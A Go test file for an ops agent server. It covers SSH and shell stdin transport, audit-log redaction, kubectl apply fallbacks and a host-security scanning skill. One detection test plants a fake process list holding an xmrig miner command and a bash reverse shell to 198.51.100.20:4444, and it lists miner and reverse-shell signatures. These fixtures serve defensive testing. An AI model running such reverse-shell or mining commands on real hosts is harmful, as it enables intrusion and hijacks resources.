package server

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"errors"
	"io"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/user/doops/agent/pkg/agentserver"
	"github.com/user/doops/protocol/api"
	"golang.org/x/crypto/ssh"
)

func TestSSHStdinTransportAndValidation(t *testing.T) {
	// 1. Validation boundaries.
	if _, _, err := agentserver.BuildSSHDialSpec(api.SSHParams{
		Host:    "127.0.0.1",
		Command: []string{"sh", "-s"},
		Stdin:   "echo ok\n",
		Sudo:    true,
	}); err == nil || !strings.Contains(err.Error(), "ssh_stdin_incompatible_with_sudo") {
		t.Fatalf("expected ssh_stdin_incompatible_with_sudo, got %v", err)
	}
	if _, _, err := agentserver.BuildSSHDialSpec(api.SSHParams{
		Host:    "127.0.0.1",
		Command: []string{"sh", "-s"},
		Stdin:   strings.Repeat("a", agentserver.MaxToolStdinBytes+1),
	}); err == nil || !strings.Contains(err.Error(), "exceeds") {
		t.Fatalf("expected stdin size limit error, got %v", err)
	}
	if _, _, err := agentserver.BuildSSHDialSpec(api.SSHParams{
		Host:  "127.0.0.1",
		Stdin: "echo ok\n",
	}); err == nil {
		t.Fatal("expected error when SSH stdin has empty command")
	}

	// 2. Audit summary redacts raw stdin and emits bytes + sha256 prefix.
	stdinCanary := "SECRET_CANARY_SCRIPT_BODY_XYZ=123\necho ok\n"
	summary := agentserver.SshAuditSummary(api.SSHParams{
		Host:    "10.0.0.5",
		Port:    22,
		Command: []string{"sh", "-c", "exec sh -s"},
		Stdin:   stdinCanary,
	})
	if strings.Contains(summary, "SECRET_CANARY_SCRIPT_BODY_XYZ") {
		t.Fatalf("sshAuditSummary leaked raw stdin: %q", summary)
	}
	if !strings.Contains(summary, "stdin_bytes=") || !strings.Contains(summary, "stdin_sha256=") {
		t.Fatalf("sshAuditSummary missing stdin digest metadata: %q", summary)
	}

	// 3. Real in-process SSH server verifying command line + stdin stream.
	_, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	signer, err := ssh.NewSignerFromKey(priv)
	if err != nil {
		t.Fatal(err)
	}
	cfg := &ssh.ServerConfig{
		PasswordCallback: func(c ssh.ConnMetadata, pass []byte) (*ssh.Permissions, error) {
			if c.User() == "ops" && string(pass) == "synthetic-pass" {
				return &ssh.Permissions{}, nil
			}
			return nil, errors.New("denied")
		},
	}
	cfg.AddHostKey(signer)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ln.Close() })

	var (
		mu          sync.Mutex
		capturedCmd string
		capturedIn  string
	)
	go func() {
		for {
			raw, acceptErr := ln.Accept()
			if acceptErr != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				sconn, chans, reqs, hsErr := ssh.NewServerConn(c, cfg)
				if hsErr != nil {
					return
				}
				defer sconn.Close()
				go ssh.DiscardRequests(reqs)
				for newCh := range chans {
					if newCh.ChannelType() != "session" {
						_ = newCh.Reject(ssh.UnknownChannelType, "unsupported")
						continue
					}
					ch, creqs, chErr := newCh.Accept()
					if chErr != nil {
						continue
					}
					go func(channel ssh.Channel, in <-chan *ssh.Request) {
						defer channel.Close()
						for req := range in {
							if req.Type != "exec" {
								_ = req.Reply(false, nil)
								continue
							}
							var payload struct{ Command string }
							_ = ssh.Unmarshal(req.Payload, &payload)
							_ = req.Reply(true, nil)
							body, _ := io.ReadAll(channel)
							mu.Lock()
							capturedCmd = payload.Command
							capturedIn = string(body)
							mu.Unlock()
							_, _ = io.WriteString(channel, "STDIN_DELIVERED_OK\n")
							_, _ = channel.SendRequest("exit-status", false, ssh.Marshal(struct{ Status uint32 }{0}))
							return
						}
					}(ch, creqs)
				}
			}(raw)
		}
	}()

	host, portStr, _ := net.SplitHostPort(ln.Addr().String())
	port, _ := agentserver.ParseSSHPort(portStr)
	var m inventoryMachine
	m.AssetID = "srv-1"
	m.Name = "web-01"
	m.Cluster = "prod"
	m.Instance = "edge-1"
	remoteCmdStr := buildSSHStdinScriptCommand("exec python3 -", m, "run_test1", map[string]string{"mode": "quick"})

	params := api.SSHParams{
		SessionID:         "sess-stdin",
		Host:              host,
		Port:              port,
		Username:          "ops",
		Command:           []string{"sh", "-c", remoteCmdStr},
		Stdin:             stdinCanary,
		ConnectTimeoutSec: 5,
		SSHStrictHostKey:  "no",
	}
	spec, remoteCmd, err := agentserver.BuildSSHDialSpec(params)
	if err != nil {
		t.Fatalf("buildSSHDialSpec: %v", err)
	}
	spec.Password = "synthetic-pass"
	spec.Pool = agentserver.NewSSHConnPool(agentserver.SshPoolConfig{})
	t.Cleanup(spec.Pool.Close)

	var outBuf strings.Builder
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	exitCode, preExec, runErr := agentserver.RunNativeSSHExec(ctx, spec, remoteCmd, func(ev agentserver.NotificationEvent) {
		outBuf.WriteString(ev.Data)
	}, nil)
	if runErr != nil || exitCode != 0 || preExec {
		t.Fatalf("runNativeSSHExec failed: exit=%d preExec=%v err=%v", exitCode, preExec, runErr)
	}
	if !strings.Contains(outBuf.String(), "STDIN_DELIVERED_OK") {
		t.Fatalf("unexpected stdout: %q", outBuf.String())
	}

	mu.Lock()
	gotCmd, gotIn := capturedCmd, capturedIn
	mu.Unlock()
	if strings.Contains(gotCmd, "base64") || strings.Contains(gotCmd, "gzip") {
		t.Fatalf("remote exec command must not use base64/gzip pipe: %q", gotCmd)
	}
	if !strings.Contains(gotCmd, "exec python3 -") || !strings.Contains(gotCmd, "DOOPS_TARGET_CLUSTER=") || !strings.Contains(gotCmd, "prod") {
		t.Fatalf("remote exec command missing expected env/interpreter: %q", gotCmd)
	}
	if gotIn != stdinCanary {
		t.Fatalf("remote stdin mismatch: got %q want %q", gotIn, stdinCanary)
	}
}

func TestSplitSSHScriptsAndLegacyFallback(t *testing.T) {
	md, files, err := loadBuiltinSkillPackage(defaultSystemSkillSpec{Slug: "host-security"})
	if err != nil {
		t.Fatalf("load host-security: %v", err)
	}
	sk := platformSkillRecord{Slug: "host-security", SkillMD: md, Files: files}
	entry := monitorScriptSource(sk, "scripts/inspect.sh")

	py, fb, split := resolveSplitSSHScripts(sk, "scripts/inspect.sh", entry)
	if !split || strings.TrimSpace(py) == "" || strings.TrimSpace(fb) == "" {
		t.Fatalf("expected host-security split scripts (split=%v py=%d fb=%d)", split, len(py), len(fb))
	}

	// Admin-customized monolithic inspect.sh must NOT be overridden by collect.py.
	customEntry := "#!/usr/bin/env sh\necho custom-admin-script\n"
	if _, _, customSplit := resolveSplitSSHScripts(sk, "scripts/inspect.sh", customEntry); customSplit {
		t.Fatal("admin-customized inspect.sh must not resolve as split script")
	}

	// Legacy single-stream synthesis for old Agents without sshStdin must be valid sh and fit budget.
	legacy := composeLegacySSHScript(sk, "scripts/inspect.sh", entry)
	tmpFile := filepath.Join(t.TempDir(), "legacy.sh")
	if err := os.WriteFile(tmpFile, []byte(legacy), 0o755); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("sh", "-n", tmpFile).CombinedOutput(); err != nil {
		t.Fatalf("legacy synthesized script failed sh -n: %v\n%s", err, out)
	}
	var m inventoryMachine
	m.AssetID = "srv-1"
	m.Name = "node-1"
	m.Cluster = "c1"
	m.Instance = "i1"
	if _, err := encodeSSHScriptCommand(legacy, m, "run_legacy", nil); err != nil {
		t.Fatalf("legacy synthesized script failed encodeSSHScriptCommand: %v", err)
	}

	// python3-missing detection for automatic fallback to fallback.sh.
	if !isPython3MissingSSHOutput("sh: 1: python3: not found", errors.New("exit status 127")) {
		t.Fatal("expected exit 127 python3 missing to trigger fallback")
	}
	if isPython3MissingSSHOutput("permission denied", errors.New("exit status 1")) {
		t.Fatal("unrelated error must not trigger python3 fallback")
	}
}

func TestShellStdinKubectlApplyAndLegacyFallback(t *testing.T) {
	// 1. Real subprocess execution with executeRawCommandWithStdin.
	yamlCanary := "apiVersion: rbac.authorization.k8s.io/v1\nkind: Role\nmetadata:\n  name: demo\n"
	ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
	defer cancel()
	cmd, stdoutPipe, stderrPipe, err := agentserver.ExecuteRawCommandWithStdin(ctx, "cat", yamlCanary)
	if err != nil {
		t.Fatalf("executeRawCommandWithStdin: %v", err)
	}
	outBytes, _ := io.ReadAll(stdoutPipe)
	_, _ = io.ReadAll(stderrPipe)
	if err := cmd.Wait(); err != nil {
		t.Fatalf("cat wait: %v", err)
	}
	if string(outBytes) != yamlCanary {
		t.Fatalf("stdin mismatch: got %q want %q", string(outBytes), yamlCanary)
	}

	// 2. k8sRBACHandler uses clean `kubectl apply -f -` + Stdin when Agent advertises ShellStdin.
	newHub := &GatewayHub{
		registry: &AgentRegistry{
			sessions: map[string]*GatewayAgent{
				tunnelKey("c1", "i1"): {Cluster: "c1", Instance: "i1", ShellStdin: true},
			},
		},
	}
	var gotCmd, gotStdin string
	hNew := &k8sRBACHandler{
		hub: newHub,
		runShellWithStdin: func(ctx context.Context, cluster, instance, sessionID, command, stdin string) (string, error) {
			gotCmd = command
			gotStdin = stdin
			return "role.rbac.authorization.k8s.io/demo configured (server dry run)", nil
		},
		runShell: func(ctx context.Context, cluster, instance, sessionID, command string) (string, error) {
			t.Fatalf("unexpected legacy runShell call when ShellStdin=true: %q", command)
			return "", nil
		},
	}
	if _, err := hNew.runKubectlApplyYAML(context.Background(), "c1", "i1", yamlCanary, true); err != nil {
		t.Fatalf("runKubectlApplyYAML (new agent): %v", err)
	}
	if gotCmd != "kubectl apply --dry-run=server -f -" || strings.Contains(gotCmd, "base64") {
		t.Fatalf("unexpected new-agent kubectl command: %q", gotCmd)
	}
	if gotStdin != yamlCanary {
		t.Fatalf("unexpected stdin YAML: %q", gotStdin)
	}

	// 3. Old Agent without ShellStdin falls back cleanly to legacy base64 pipe.
	oldHub := &GatewayHub{
		registry: &AgentRegistry{
			sessions: map[string]*GatewayAgent{
				tunnelKey("c1", "i1"): {Cluster: "c1", Instance: "i1", ShellStdin: false},
			},
		},
	}
	var legacyCmd string
	hOld := &k8sRBACHandler{
		hub: oldHub,
		runShellWithStdin: func(ctx context.Context, cluster, instance, sessionID, command, stdin string) (string, error) {
			t.Fatalf("unexpected runShellWithStdin on old agent without ShellStdin")
			return "", nil
		},
		runShell: func(ctx context.Context, cluster, instance, sessionID, command string) (string, error) {
			legacyCmd = command
			return "role.rbac.authorization.k8s.io/demo configured", nil
		},
	}
	if _, err := hOld.runKubectlApplyYAML(context.Background(), "c1", "i1", yamlCanary, false); err != nil {
		t.Fatalf("runKubectlApplyYAML (old agent): %v", err)
	}
	if !strings.Contains(legacyCmd, "base64 -d | kubectl apply -f -") {
		t.Fatalf("expected legacy base64 fallback command, got %q", legacyCmd)
	}
}

func TestHostSecurityPOSIXFallbackNoSignatureInArgv(t *testing.T) {
	realGrep, err := exec.LookPath("grep")
	if err != nil {
		t.Skip("grep not available")
	}
	fallbackPath := builtinSkillDiskPath("host-security", "scripts", "fallback.sh")
	fallbackBytes, err := os.ReadFile(fallbackPath)
	if err != nil {
		t.Fatalf("read fallback.sh: %v", err)
	}

	runCase := func(t *testing.T, mode string) {
		t.Helper()
		tmp := t.TempDir()
		binDir := filepath.Join(tmp, "bin")
		etcDir := filepath.Join(tmp, "etc")
		if err := os.MkdirAll(binDir, 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(etcDir, 0o755); err != nil {
			t.Fatal(err)
		}
		_ = os.WriteFile(filepath.Join(etcDir, "passwd"), []byte("root:x:0:0:root:/root:/bin/sh\n"), 0o644)

		argvLog := filepath.Join(tmp, "grep_argv.log")
		grepShim := "#!/bin/sh\nprintf '%s\\n' \"$*\" >> " + agentserver.ShellQuote(argvLog) + "\nexec " + agentserver.ShellQuote(realGrep) + " \"$@\"\n"
		if err := os.WriteFile(filepath.Join(binDir, "grep"), []byte(grepShim), 0o755); err != nil {
			t.Fatal(err)
		}
		psShim := "#!/bin/sh\ncat <<'EOF'\n9001 xmrig /tmp/xmrig --url stratum+tcp://pool.example.invalid:3333\n9002 bash bash -i >& /dev/tcp/198.51.100.20/4444 0>&1\nEOF\n"
		if err := os.WriteFile(filepath.Join(binDir, "ps"), []byte(psShim), 0o755); err != nil {
			t.Fatal(err)
		}

		var cmd *exec.Cmd
		if mode == "file" {
			cmd = exec.Command("sh", fallbackPath)
		} else {
			cmd = exec.Command("sh", "-s")
			cmd.Stdin = bytes.NewReader(fallbackBytes)
		}
		cmd.Env = []string{
			"PATH=" + binDir + ":" + os.Getenv("PATH"),
			"DOOPS_SEC_ETC_ROOT=" + etcDir,
			"DOOPS_SEC_PROC_ROOT=" + filepath.Join(tmp, "proc"),
		}
		out, runErr := cmd.CombinedOutput()
		if runErr != nil {
			t.Fatalf("mode=%s fallback failed: %v\n%s", mode, runErr, out)
		}
		parsed := extractInspectionArtifact(string(out), "host-test", "security")
		if parsed.Status != "critical" {
			t.Fatalf("mode=%s status=%q want critical\n%s", mode, parsed.Status, out)
		}
		var payload map[string]any
		if err := json.Unmarshal([]byte(parsed.JSON), &payload); err != nil {
			t.Fatalf("mode=%s invalid json: %v", mode, err)
		}
		checks := map[string]string{}
		for _, c := range parsed.Checks {
			checks[c.ID] = c.Status
		}
		if checks["sec.mining"] != "critical" || checks["sec.process"] != "critical" {
			t.Fatalf("mode=%s expected sec.mining & sec.process critical, got %+v", mode, checks)
		}

		loggedArgvBytes, _ := os.ReadFile(argvLog)
		loggedArgv := strings.ToLower(string(loggedArgvBytes))
		for _, sig := range []string{"xmrig", "kinsing", "kdevtmpfsi", "stratum", "/dev/tcp/", "bash -i", "nc -e"} {
			if strings.Contains(loggedArgv, sig) {
				t.Errorf("mode=%s leaked signature %q in grep argv:\n%s", mode, sig, loggedArgv)
			}
		}
	}

	t.Run("local_rules_file_mode", func(t *testing.T) { runCase(t, "file") })
	t.Run("ssh_stdin_posix_case_mode", func(t *testing.T) { runCase(t, "stdin") })
}

func TestAgentEntrypointAuditHookPreservesHistoryAndIdempotent(t *testing.T) {
	entrypointPath := filepath.Join("..", "..", "..", "agent", "agent-entrypoint.sh")
	raw, err := os.ReadFile(entrypointPath)
	if err != nil {
		t.Fatalf("read agent-entrypoint.sh: %v", err)
	}
	text := string(raw)
	if strings.Contains(text, "unset HISTFILE") || strings.Contains(text, "HISTFILE=/dev/null") {
		t.Fatal("agent-entrypoint.sh must not disable bash history via unset HISTFILE or HISTFILE=/dev/null")
	}

	// Extract the audit hook installation block and execute it twice against a temp root.
	start := strings.Index(text, "# ========== 执行审计钩子")
	end := strings.Index(text, "# ========== doagent 配置")
	if start < 0 || end <= start {
		t.Fatalf("could not locate audit hook block in agent-entrypoint.sh")
	}
	tmpRoot := t.TempDir()
	block := strings.ReplaceAll(text[start:end], "/root", tmpRoot)
	snippet := filepath.Join(tmpRoot, "hook.sh")
	if err := os.WriteFile(snippet, []byte("#!/bin/bash\nset -euo pipefail\n"+block), 0o755); err != nil {
		t.Fatal(err)
	}
	for i := 0; i < 2; i++ {
		if out, err := exec.Command("bash", snippet).CombinedOutput(); err != nil {
			t.Fatalf("run %d of audit hook snippet failed: %v\n%s", i+1, err, out)
		}
	}
	bashrcBytes, err := os.ReadFile(filepath.Join(tmpRoot, ".bashrc"))
	if err != nil {
		t.Fatalf("read generated .bashrc: %v", err)
	}
	bashrc := string(bashrcBytes)
	if strings.Count(bashrc, "# DOOPS_AUDIT_HOOK_V2") != 1 {
		t.Fatalf("expected idempotent single audit hook marker, got %d occurrences", strings.Count(bashrc, "# DOOPS_AUDIT_HOOK_V2"))
	}
	if !strings.Contains(bashrc, `export HISTFILE="`+filepath.Join(tmpRoot, ".doops/audit/.bash_history")+`"`) {
		t.Fatalf("expected HISTFILE pointing to managed audit directory, got:\n%s", bashrc)
	}
}

func TestProtocolCapabilitiesAndPayloadGate(t *testing.T) {
	ag := &GatewayAgent{}
	ag.applyInitializeResult(map[string]interface{}{
		"capabilities": map[string]interface{}{
			"protocols": map[string]interface{}{
				agentserver.SshStdinProtocol:    agentserver.SshStdinCapability(),
				agentserver.ShellStdinProtocol:  agentserver.ShellStdinCapability(),
				agentserver.SshSFTPExecProtocol: agentserver.SshSFTPExecCapability(),
			},
		},
	})
	if !ag.SSHStdin || !ag.ShellStdin || !ag.SSHSFTPExec {
		t.Fatalf("expected all 3 capabilities parsed true, got sshStdin=%v shellStdin=%v sshSftpExec=%v", ag.SSHStdin, ag.ShellStdin, ag.SSHSFTPExec)
	}
	caps := clientCapabilitiesFor(ag, 0)
	protos, _ := caps["protocols"].(map[string]interface{})
	for _, key := range []string{agentserver.SshStdinProtocol, agentserver.ShellStdinProtocol, agentserver.SshSFTPExecProtocol} {
		if protos[key] == nil {
			t.Errorf("clientCapabilitiesFor missing %q", key)
		}
	}

	oldAgent := &GatewayAgent{}
	if msg := checkToolPayloadProtocolSupport(oldAgent, "doops_ssh", api.SSHParams{Stdin: "echo 1"}, api.ShellParams{}); !strings.Contains(msg, "ssh_stdin_unsupported") {
		t.Fatalf("expected ssh_stdin_unsupported, got %q", msg)
	}
	if msg := checkToolPayloadProtocolSupport(oldAgent, "doops_ssh", api.SSHParams{StageFiles: []api.SSHStagedFile{{RelPath: "a.sh", Content: "echo 1"}}}, api.ShellParams{}); !strings.Contains(msg, "ssh_sftp_exec_unsupported") {
		t.Fatalf("expected ssh_sftp_exec_unsupported, got %q", msg)
	}
	if msg := checkToolPayloadProtocolSupport(oldAgent, "doops_shell", api.SSHParams{}, api.ShellParams{Stdin: "kind: Role"}); !strings.Contains(msg, "shell_stdin_unsupported") {
		t.Fatalf("expected shell_stdin_unsupported, got %q", msg)
	}
	// Normal commands without Stdin / StageFiles must pass on old Agents.
	if msg := checkToolPayloadProtocolSupport(oldAgent, "doops_ssh", api.SSHParams{Command: []string{"uname", "-a"}}, api.ShellParams{}); msg != "" {
		t.Fatalf("normal ssh unexpectedly blocked on old agent: %q", msg)
	}
	if msg := checkToolPayloadProtocolSupport(oldAgent, "doops_shell", api.SSHParams{}, api.ShellParams{Command: "kubectl get pods"}); msg != "" {
		t.Fatalf("normal shell unexpectedly blocked on old agent: %q", msg)
	}
	// Capable Agent accepts all three.
	if msg := checkToolPayloadProtocolSupport(ag, "doops_ssh", api.SSHParams{Stdin: "echo 1", StageFiles: []api.SSHStagedFile{{RelPath: "a.sh", Content: "x"}}}, api.ShellParams{}); msg != "" {
		t.Fatalf("capable agent unexpectedly blocked: %q", msg)
	}
	if msg := checkToolPayloadProtocolSupport(ag, "doops_shell", api.SSHParams{}, api.ShellParams{Stdin: "kind: Role"}); msg != "" {
		t.Fatalf("capable agent unexpectedly blocked on shell stdin: %q", msg)
	}
}

func TestHandleToolShellStdinRPCBoundaries(t *testing.T) {
	gw := &agentserver.Gateway{}
	invoke := func(params api.ShellParams) (api.JSONRPCResponse, string) {
		raw, _ := json.Marshal(params)
		var resp api.JSONRPCResponse
		var streamed strings.Builder
		gw.HandleToolShell(agentserver.ToolInvocation{
			Ctx:       context.Background(),
			ReqID:     1,
			Args:      raw,
			SessionID: "sess-rpc-stdin",
			WriteJSON: func(v interface{}) {
				if r, ok := v.(api.JSONRPCResponse); ok {
					resp = r
				}
			},
			PushProgress: func(ev agentserver.NotificationEvent) {
				streamed.WriteString(ev.Data)
			},
			WritePolicyDenial: func(error) bool { return false },
		})
		return resp, streamed.String()
	}

	// 1. Stdin + Sudo rejected with -32602.
	resp, _ := invoke(api.ShellParams{SessionID: "s1", Command: "cat", Stdin: "hi", Sudo: true})
	if resp.Error == nil || resp.Error.Code != -32602 || !strings.Contains(resp.Error.Message, "shell_stdin_incompatible_with_sudo") {
		t.Fatalf("expected -32602 shell_stdin_incompatible_with_sudo, got %+v", resp.Error)
	}

	// 2. Oversized Stdin rejected with -32602.
	resp, _ = invoke(api.ShellParams{SessionID: "s1", Command: "cat", Stdin: strings.Repeat("x", agentserver.MaxToolStdinBytes+1)})
	if resp.Error == nil || resp.Error.Code != -32602 || !strings.Contains(resp.Error.Message, "exceeds") {
		t.Fatalf("expected -32602 size limit error, got %+v", resp.Error)
	}

	// 3. Valid Stdin streamed cleanly through real subprocess.
	resp, streamed := invoke(api.ShellParams{SessionID: "s1", Command: "cat", Stdin: "hello-rpc-stdin\n"})
	if resp.Error != nil {
		t.Fatalf("unexpected RPC error: %+v", resp.Error)
	}
	if !strings.Contains(streamed, "hello-rpc-stdin") {
		t.Fatalf("expected streamed stdin output, got %q", streamed)
	}
}

func TestSSHSkillTransportPlanAndStateMachine(t *testing.T) {
	md, files, err := loadBuiltinSkillPackage(defaultSystemSkillSpec{Slug: "host-security"})
	if err != nil {
		t.Fatal(err)
	}
	sk := platformSkillRecord{Slug: "host-security", SkillMD: md, Files: files}
	entry := monitorScriptSource(sk, "scripts/inspect.sh")
	var m inventoryMachine
	m.AssetID = "srv-sm"
	m.Name = "node-sm"
	m.Cluster = "c1"
	m.Instance = "i1"

	// 1. buildSSHStagedSkillFiles excludes plugin.yaml, preserves scripts/* & rules/*, sets 0700/0600.
	staged, sha, ok := buildSSHStagedSkillFiles(sk, "scripts/inspect.sh")
	if !ok || sha == "" {
		t.Fatal("expected buildSSHStagedSkillFiles ok")
	}
	modeByPath := map[string]uint32{}
	for _, f := range staged {
		if strings.HasSuffix(f.RelPath, "plugin.yaml") {
			t.Fatalf("plugin.yaml must not be staged onto target host")
		}
		modeByPath[f.RelPath] = f.Mode
	}
	if modeByPath["scripts/inspect.sh"] != 0o700 || modeByPath["scripts/collect.py"] != 0o700 || modeByPath["scripts/rules/miner_patterns.txt"] != 0o600 {
		t.Fatalf("unexpected staged file modes: %+v", modeByPath)
	}

	// Over-limit file count (>16) must return ok=false.
	tooMany := platformSkillRecord{Slug: "big", Files: make([]agentserver.PlatformSkillFile, 0, 18)}
	tooMany.Files = append(tooMany.Files, agentserver.PlatformSkillFile{Path: "scripts/inspect.sh", Content: "echo 1"})
	for i := 0; i < 17; i++ {
		tooMany.Files = append(tooMany.Files, agentserver.PlatformSkillFile{Path: "scripts/f" + string(rune('a'+i)) + ".txt", Content: "x"})
	}
	if _, _, ok := buildSSHStagedSkillFiles(tooMany, "scripts/inspect.sh"); ok {
		t.Fatal("expected >16 files to be rejected by buildSSHStagedSkillFiles")
	}

	// 2. Full 3-step auto cascade: SFTP unavailable -> ssh_stdin python3 (exit 127) -> ssh_stdin fallback.sh.
	steps, planErr := buildSSHSkillTransportPlan(sshSkillTransportConfig{
		Mode: "auto", CanSFTP: true, CanStdin: true, StageCleanup: false,
		Skill: sk, CleanEntrypoint: "scripts/inspect.sh", ScriptContent: entry, Machine: m, RunID: "run_sm1",
	})
	if planErr != nil || len(steps) != 3 {
		t.Fatalf("expected 3 steps in auto mode, got len=%d planErr=%+v", len(steps), planErr)
	}
	if !strings.HasPrefix(steps[0].StageSubdir, "host-security/") || strings.HasSuffix(steps[0].StageSubdir, "run_sm1") {
		t.Fatalf("StageCleanup=false must use content-addressed <slug>/<sha12> subdir, got %q", steps[0].StageSubdir)
	}
	var attempts []string
	res := executeSSHSkillTransportPlan(steps, func(step sshSkillTransportStep) (string, error, bool) {
		attempts = append(attempts, step.Transport+":"+step.RuntimeFallback)
		switch len(attempts) {
		case 1:
			return "sftp_stage_unavailable: subsystem request failed", errors.New("exit status 255"), false
		case 2:
			return "sh: 1: python3: not found", errors.New("exit status 127"), false
		default:
			return "FALLBACK_JSON_OK", nil, false
		}
	})
	if res.Err != nil || res.Cleaned != "FALLBACK_JSON_OK" || res.ExecutedStep.Transport != "ssh_stdin" || res.ExecutedStep.RuntimeFallback != "posix_sh" {
		t.Fatalf("unexpected cascade result: %+v", res)
	}
	if res.SFTPFallbackReason == "" || len(attempts) != 3 {
		t.Fatalf("expected 3 attempts + sftp_fallback_reason, got attempts=%v reason=%q", attempts, res.SFTPFallbackReason)
	}

	// 3. Strict sftp mode fails closed on old Agent and never downgrades on runtime failure.
	if _, pErr := buildSSHSkillTransportPlan(sshSkillTransportConfig{
		Mode: "sftp", CanSFTP: false, CanStdin: true,
		Skill: sk, CleanEntrypoint: "scripts/inspect.sh", ScriptContent: entry, Machine: m, RunID: "run_sm2",
	}); pErr == nil || pErr.Reason != agentserver.SftpStageUnavailablePrefix {
		t.Fatalf("strict sftp mode without CanSFTP must fail closed, got %+v", pErr)
	}
	sftpOnly, pErr := buildSSHSkillTransportPlan(sshSkillTransportConfig{
		Mode: "sftp", CanSFTP: true, CanStdin: true, StageCleanup: true,
		Skill: sk, CleanEntrypoint: "scripts/inspect.sh", ScriptContent: entry, Machine: m, RunID: "run_sm3",
	})
	if pErr != nil || len(sftpOnly) != 1 || sftpOnly[0].FallbackOn != nil {
		t.Fatalf("strict sftp mode must emit single non-fallback step, got %+v (err=%+v)", sftpOnly, pErr)
	}

	// 4. Legacy mode / old Agent without capabilities falls back to ssh_legacy_encoded.
	legacySteps, pErr := buildSSHSkillTransportPlan(sshSkillTransportConfig{
		Mode: "auto", CanSFTP: false, CanStdin: false,
		Skill: sk, CleanEntrypoint: "scripts/inspect.sh", ScriptContent: entry, Machine: m, RunID: "run_sm4",
	})
	if pErr != nil || len(legacySteps) != 1 || legacySteps[0].Transport != "ssh_legacy_encoded" {
		t.Fatalf("expected ssh_legacy_encoded on old agent, got %+v (err=%+v)", legacySteps, pErr)
	}

	// 5. Env helpers parse defaults & overrides accurately.
	t.Setenv("DOOPS_SSH_SCRIPT_TRANSPORT", "SFTP")
	if got := configuredSSHScriptTransport(); got != "sftp" {
		t.Fatalf("configuredSSHScriptTransport=%q want sftp", got)
	}
	t.Setenv("DOOPS_SSH_SCRIPT_TRANSPORT", "bogus")
	if got := configuredSSHScriptTransport(); got != "auto" {
		t.Fatalf("invalid DOOPS_SSH_SCRIPT_TRANSPORT must default to auto, got %q", got)
	}
	t.Setenv("DOOPS_SSH_STAGE_CLEANUP", "false")
	if configuredSSHStageCleanup() {
		t.Fatal("DOOPS_SSH_STAGE_CLEANUP=false must return false")
	}
}

func TestAllSixBuiltinScriptsMinimalPathFallback(t *testing.T) {
	// Build a minimal PATH with core POSIX utils, intentionally omitting python3, kubectl, and dirname.
	minBin := t.TempDir()
	for _, tool := range []string{"sh", "cat", "printf", "sed", "awk", "tr", "grep", "wc", "head", "hostname", "uname", "ps", "df", "date"} {
		if p, err := exec.LookPath(tool); err == nil {
			_ = os.Symlink(p, filepath.Join(minBin, tool))
		}
	}
	for _, spec := range builtinSystemSkills {
		t.Run(spec.Slug, func(t *testing.T) {
			scriptPath := builtinSkillDiskPath(spec.Slug, "scripts", "inspect.sh")
			cmd := exec.Command("/bin/sh", scriptPath)
			cmd.Env = []string{
				"PATH=" + minBin,
				"DOOPS_TARGET_CLUSTER=c-min",
				"DOOPS_TARGET_INSTANCE=i-min",
			}
			out, err := cmd.CombinedOutput()
			if err != nil {
				t.Fatalf("%s minimal-PATH fallback failed: %v\n%s", spec.Slug, err, out)
			}
			parsed := extractInspectionArtifact(string(out), "min-host", "inspection")
			if strings.TrimSpace(string(parsed.JSON)) == "" {
				t.Fatalf("%s minimal-PATH fallback produced empty JSON:\n%s", spec.Slug, out)
			}
			var decoded map[string]any
			if err := json.Unmarshal(parsed.JSON, &decoded); err != nil {
				t.Fatalf("%s minimal-PATH fallback produced invalid JSON: %v\n%s", spec.Slug, err, string(parsed.JSON))
			}
		})
	}
}
